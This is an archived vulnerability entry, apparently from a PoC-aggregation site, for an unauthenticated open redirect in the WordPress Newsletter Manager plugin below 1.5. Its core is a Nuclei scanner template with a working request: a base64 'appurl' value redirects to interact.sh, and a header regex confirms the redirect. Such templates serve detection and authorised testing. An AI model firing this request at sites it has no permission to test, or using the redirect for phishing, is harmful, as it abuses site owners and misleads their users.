---
title: 'newsletter-open-redirect: WordPress Newsletter Manager < 1.5 - Unauthenticated Open Redirect'
cve: ''
severity: 中危
type: ''
vendor: wordpress
product: WordPress Newsletter Manager
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/newsletter-open-redirect.yaml
biupoc_url: https://poc.biu.life/ti/mEe3pHOVtmtIczhKDVudxW2hY3rHSuqA8fOLvhPmymF75CoF-TEhj5UfembGsdy_lymhKV668OrnEQP5N33bSxDFe2v6qE-Y4_KQoe_Xo7Qk9rRq9LaotlVRSDE6W3l4c8Y6EC8q
references:
- https://wpscan.com/vulnerability/847b3878-da9e-47d6-bc65-3cfd2b3dc1c1/
- https://docs.horizon3.ai/knowledge_base/weaknesses/
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v8.8.5
---

# newsletter-open-redirect: WordPress Newsletter Manager < 1.5 - Unauthenticated Open Redirect

> 数据来源：[BiuPoC](https://poc.biu.life/ti/mEe3pHOVtmtIczhKDVudxW2hY3rHSuqA8fOLvhPmymF75CoF-TEhj5UfembGsdy_lymhKV668OrnEQP5N33bSxDFe2v6qE-Y4_KQoe_Xo7Qk9rRq9LaotlVRSDE6W3l4c8Y6EC8q) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：WordPress Newsletter Manager
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

WordPress Newsletter Manager < 1.5 is susceptible to an open redirect vulnerability. The plugin used base64 encoded user input in the appurl parameter without validation to redirect users using the header() PHP function, leading to an open redirect issue.

## PoC

```yaml
id: newsletter-open-redirect

info:
  name: WordPress Newsletter Manager < 1.5 - Unauthenticated Open Redirect
  author: dhiyaneshDk
  severity: medium
  description: WordPress Newsletter Manager < 1.5 is susceptible to an open redirect vulnerability. The plugin used base64 encoded user input in the appurl parameter without validation to redirect users using the header() PHP function, leading to an open redirect issue.
  reference:
    - https://wpscan.com/vulnerability/847b3878-da9e-47d6-bc65-3cfd2b3dc1c1
  classification:
    cwe-id: CWE-601
  metadata:
    max-request: 1
  tags: redirect,wp-plugin,newsletter,wp,wpscan,wordpress,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/?wp_nlm=confirmation&appurl=aHR0cDovL2ludGVyYWN0LnNo"

    matchers:
      - type: regex
        part: header
        regex:
          - '(?m)^(?:Location\s*?:\s*?)(?:https?:\/\/|\/\/|\/\\\\|\/\\)(?:[a-zA-Z0-9\-_\.@]*)interact\.sh\/?(\/|[^.].*)?$' # https://regex101.com/r/L403F0/1
# digest: 4a0a00473045022100d4f59b82e3fdf4799025b95b5c371ee90ab02baae9cdbfce3c55a902b49d215e02204348d4d3d08f19a1c590e9f42488c241468e961c9ba11777b638bd41a9d8754f:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_newsletter-open-redirect-wordpress-newsletter-manager-1-5-unauthenticated-open-redirect.yaml`](../../pocs/2025/2025_newsletter-open-redirect-wordpress-newsletter-manager-1-5-unauthenticated-open-redirect.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/newsletter-open-redirect.yaml
- https://wpscan.com/vulnerability/847b3878-da9e-47d6-bc65-3cfd2b3dc1c1/
- https://docs.horizon3.ai/knowledge_base/weaknesses/
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v8.8.5
